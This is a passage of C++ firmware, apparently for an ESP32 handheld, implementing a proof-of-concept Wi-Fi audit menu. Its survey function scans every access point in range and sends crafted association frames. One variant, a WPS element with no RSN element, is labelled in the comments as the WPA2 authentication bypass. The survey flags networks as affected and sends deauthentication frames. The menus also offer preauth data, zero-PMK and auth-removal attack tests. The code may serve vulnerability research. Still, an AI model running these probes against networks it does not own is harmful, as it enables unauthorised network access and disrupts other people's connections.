//   A: RSN+TAIL (plain WPA2 assoc, no WSC)          - baseline accept
//   B: RSN+TAIL+WSC (valid RSN + WSC IE)            - normal on WPA2
//   C: TAIL+WSC (WSC IE, NO RSN element)            - the actual bypass
// C accepted on a network that advertises RSN/WPA is the vulnerability.
// On open networks C is meaningless (assoc legitimately carries no RSN).

struct SurveyAp {
    String ssid;
    uint8_t bssid[6];
    uint8_t channel;
    int32_t rssi;
    int authMode;
};

struct SurveyRow {
    SurveyAp ap;
    bool beaconSeen = false, rsnSeen = false, wpaSeen = false, wpsSeen = false;
    bool pmfCapable = false, pmfRequired = false;
    String akms;
    String resA, resB, resC;
    String verdict;
};

void runSurveyAll() {
    drawMainBorderWithTitle("MTPoC Survey");
    padprintln("Scanning networks...");
    Serial.println("[mtpoc] survey: scanning");

    int nets = WiFi.scanNetworks(false, showHiddenNetworks);
    if (nets <= 0) {
        displayError("No networks found", true);
        return;
    }

    std::vector<SurveyAp> aps;
    for (int i = 0; i < nets; i++) {
        SurveyAp a;
        a.ssid = WiFi.SSID(i);
        memcpy(a.bssid, WiFi.BSSID(i), 6);
        a.channel = static_cast<uint8_t>(WiFi.channel(i));
        a.rssi = WiFi.RSSI(i);
        a.authMode = WiFi.encryptionType(i);
        bool dup = false;
        for (const auto &o : aps)
            if (memcmp(o.bssid, a.bssid, 6) == 0) { dup = true; break; }
        if (!dup) aps.push_back(a);
    }
    Serial.printf("[mtpoc] survey: %u unique APs\n", (unsigned)aps.size());

    if (!startRadio(aps[0].channel)) {
        displayError("Wi-Fi radio start failed", true);
        return;
    }

    std::vector<uint8_t> iesA, iesB, iesC;
    appendBytes(iesA, RSN_PSK_PMF, sizeof(RSN_PSK_PMF));
    appendBytes(iesA, TAIL, sizeof(TAIL));
    iesB = iesA;
    appendBytes(iesB, WSC_SHORT, sizeof(WSC_SHORT));
    appendBytes(iesC, TAIL, sizeof(TAIL));
    appendBytes(iesC, WSC_SHORT, sizeof(WSC_SHORT));

    std::vector<SurveyRow> rows;
    bool aborted = false;
    for (size_t i = 0; i < aps.size() && !aborted; i++) {
        SurveyAp &ap = aps[i];
        SurveyRow row;
        row.ap = ap;
        String disp = ap.ssid.length() ? ap.ssid : "<hidden " + macToString(ap.bssid).substring(9) + ">";

        drawMainBorderWithTitle("MTPoC Survey");
        padprintln("AP " + String(i + 1) + "/" + String(aps.size()) + ": " + disp);
        padprintln("ch." + String(ap.channel) + "  " + String(ap.rssi) + " dBm");
        padprintln("");
        padprintln("ESC aborts");

        memcpy(g_targetBssid, ap.bssid, 6);
        esp_wifi_set_channel(ap.channel, WIFI_SECOND_CHAN_NONE);
        resetRx();
        g_beaconRsn.seen = false;
        g_beacon.seen = false;
        waitFor(g_beaconRsn.seen, 1500, aborted);

        row.beaconSeen = g_beaconRsn.seen;
        if (row.beaconSeen) {
            row.rsnSeen = g_beaconRsn.rsnSeen;
            row.wpaSeen = g_beaconRsn.wpaSeen;
            row.wpsSeen = g_beaconRsn.wpsSeen;
            row.pmfCapable = g_beaconRsn.pmfCapable;
            row.pmfRequired = g_beaconRsn.pmfRequired;
            for (uint8_t k = 0; k < g_beaconRsn.akmCount; k++) {
                if (k) row.akms += ",";
                row.akms += akmName(g_beaconRsn.akms[k]);
            }
        }

        // Only probes when the AP beacon was heard at all - otherwise the
        // outcome would just be RF silence, not a policy answer.
        if (!row.beaconSeen) {
            row.verdict = "NO BEACON";
        } else if (ap.ssid.length() == 0) {
            row.verdict = "SKIPPED: hidden SSID (assoc needs the name)";
        } else {
            TargetInfo t;
            t.ssid = ap.ssid;
            memcpy(t.bssid, ap.bssid, 6);
            t.channel = ap.channel;
            t.rssi = ap.rssi;

            MatrixRow m;
            probeAssocRow(t, iesA, "A", aborted, m);
            row.resA = m.outcome;
            if (!aborted) {
                probeAssocRow(t, iesB, "B", aborted, m);
                row.resB = m.outcome;
            }
            if (!aborted) {
                probeAssocRow(t, iesC, "C", aborted, m);
                row.resC = m.outcome;
            }

            bool a = row.resA.startsWith("ACCEPTED"), b = row.resB.startsWith("ACCEPTED"),
                 c = row.resC.startsWith("ACCEPTED");
            bool secured = row.rsnSeen || row.wpaSeen || ap.authMode != WIFI_AUTH_OPEN;
            if (aborted)
                row.verdict = "aborted";
            else if (c && secured)
                row.verdict = "AFFECTED: no-RSN+WSC assoc accepted (PoC 01 bypass)";
            else if (b && !a)
                row.verdict = "AFFECTED: RSN assoc accepted only with WSC IE";
            else if (c)
                row.verdict = "no bypass meaning: open network";
            else if (b)
                row.verdict = "WSC path present, bypass refused";
            else
                row.verdict = "refused";
            sendFrame(buildDeauth(staAddress(PMK_STA_INDEX), 9));
            delay(150);
        }

        Serial.printf(
            "[mtpoc] survey %u/%u %s ch%u %ddBm | AKMs[%s] pmf=%d/%d wpa1=%d wps=%d | A=%s B=%s C=%s | %s\n",
            (unsigned)(i + 1), (unsigned)aps.size(), disp.c_str(), ap.channel, (int)ap.rssi,
            row.akms.c_str(), (int)row.pmfCapable, (int)row.pmfRequired, (int)row.wpaSeen,
            (int)row.wpsSeen, row.resA.c_str(), row.resB.c_str(), row.resC.c_str(), row.verdict.c_str()
        );
        rows.push_back(row);
    }

    sendFrame(buildDeauth(staAddress(PMK_STA_INDEX), 9));
    cleanupStations();
    stopRadio();

    unsigned affected = 0;
    for (const auto &r : rows)
        if (r.verdict.startsWith("AFFECTED")) affected++;

    String report = "AP survey: " + String(rows.size()) + " of " + String(aps.size()) +
                    " checked, " + String(affected) + " affected\n\n";
    for (const auto &r : rows) {
        String disp = r.ap.ssid.length() ? r.ap.ssid : "<hidden " + macToString(r.ap.bssid).substring(9) + ">";
        report += disp + "  ch" + String(r.ap.channel) + " " + String(r.ap.rssi) + "dBm\n";
        if (r.beaconSeen) {
            report += "  AKMs:" + (r.akms.length() ? " " + r.akms : " none");
            report += "  PMF:" + String(r.pmfRequired ? "req" : r.pmfCapable ? "cap" : "no");
            report += "  WPA1:" + String(r.wpaSeen ? "y" : "n") + "  WPS:" + String(r.wpsSeen ? "y" : "n") + "\n";
            if (r.resA.length() || r.resB.length() || r.resC.length())
                report += "  A:" + r.resA + " B:" + r.resB + " C:" + r.resC + "\n";
        }
        report += "  => " + r.verdict + "\n";
    }
    Serial.println("[mtpoc] SURVEY DONE, affected=" + String(affected) + "/" + String(rows.size()));
    Serial.println(report);
    showSelfTestReport("MTPoC survey", report);
}

// ---- target selection for the WiFi Atks menu ----

// Live-link check, evaluated at click time (earlier tests may have dropped
// the connection; victim tests need it up at the moment they run).
bool linkedTo(const uint8_t *bssid) {
    return WiFi.isConnected() && WiFi.BSSID() != nullptr && memcmp(WiFi.BSSID(), bssid, 6) == 0;
}

void mtpocTargetMenu(TargetInfo &target) {
    options.clear();
    options.push_back({"Run Safe Audit", [&]() { runAudit(target); }});
    options.push_back({"Probe Matrix", [&]() { runProbeMatrix(target); }});
    options.push_back({"Preauth Data Test", [&]() { runDataTest(target); }});
    options.push_back({"Zero-PMK Probe", [&]() { runZeroPmkTest(target); }});
    options.push_back({"Auth Removal Self", [&]() {
                           if (!linkedTo(target.bssid)) {
                               displayError("Needs live link to this AP (victim = own STA)", true);
                               return;
                           }
                           runAuthRemovalTest(target);
                       }});
    options.push_back({"4Addr Removal Self", [&]() {
                           if (!linkedTo(target.bssid)) {
                               displayError("Needs live link to this AP (victim = own STA)", true);
                               return;
                           }
                           runFourAddrRemovalTest(target);
                       }});
    options.push_back({"PMF CatBit Self", [&]() { runPmfCategoryTest(target); }});
    options.push_back({"Back", [&]() { returnToMenu = true; }});
    loopOptions(options, MENU_TYPE_SUBMENU, "MTPoC target");
    options.clear();
}

} // namespace

void mtpoc_target_select_menu() {
    returnToMenu = false;
    drawMainBorderWithTitle("MTPoC Audit");
    padprintln("Scanning networks...");

    int nets = WiFi.scanNetworks(false, showHiddenNetworks);
    options.clear();
    for (int i = 0; i < nets; i++) {
        wifi_ap_record_t record = {};
        memcpy(record.bssid, WiFi.BSSID(i), 6);
        record.primary = static_cast<uint8_t>(WiFi.channel(i));
        strncpy((char *)record.ssid, WiFi.SSID(i).c_str(), sizeof(record.ssid) - 1);

        String label = WiFi.SSID(i);
        if (!label.length()) label = "<Hidden " + WiFi.BSSIDstr(i) + ">";
        label += " (" + String(WiFi.RSSI(i)) + "|ch." + String(WiFi.channel(i)) + ")";
        options.push_back({label, [=]() {
                               TargetInfo t;
                               t.ssid = (const char *)record.ssid;
                               memcpy(t.bssid, record.bssid, 6);
                               memcpy(g_targetBssid, record.bssid, 6);
                               t.channel = record.primary;
                               t.rssi = WiFi.RSSI(i);
                               t.authMode = WiFi.encryptionType(i);
                               bool same = linkedTo(record.bssid);
                               t.localIp = same ? WiFi.localIP() : IPAddress(0, 0, 0, 0);
                               t.gatewayIp = same ? WiFi.gatewayIP() : IPAddress(0, 0, 0, 0);
                               mtpocTargetMenu(t);
                           }});
    }

    if (options.empty()) {
        displayError("No networks found", true);
        return;
    }
    Serial.printf("[mtpoc] target select: %u network(s) in range\n", (unsigned)options.size());
    options.insert(options.begin(), {"<Survey ALL networks>", [&]() { runSurveyAll(); }});
    options.push_back({"Back", [&]() { returnToMenu = true; }});
    loopOptions(options, MENU_TYPE_SUBMENU, "MTPoC targets");
    options.clear();
}

void mtpoc_menu() {
    returnToMenu = false;
    TargetInfo target;
    if (!findTarget(target)) {
        displayError("Connect to a Wi-Fi network first", true);
        return;
    }

    options.clear();
    options.push_back({"Run Safe Audit", [&]() { runAudit(target); }});
    options.push_back({"Preauth Data Test", [&]() { runDataTest(target); }});
    options.push_back({"Auth Removal Self", [&]() { runAuthRemovalTest(target); }});
    options.push_back({"4Addr Removal Self", [&]() { runFourAddrRemovalTest(target); }});
    options.push_back({"Zero-PMK Probe", [&]() { runZeroPmkTest(target); }});
    options.push_back({"Probe Matrix", [&]() { runProbeMatrix(target); }});
    options.push_back({"PMF CatBit Self", [&]() { runPmfCategoryTest(target); }});
    options.push_back({"Refresh Target", [&]() { mtpoc_menu(); }});
    options.push_back({"Back", [&]() { returnToMenu = true; }});
    loopOptions(options, MENU_TYPE_SUBMENU, "MTPoC");
    options.clear();
}

#else // LITE_VERSION: stubs so callers link
void mtpoc_menu() {}
void mtpoc_target_select_menu() {}
#endif
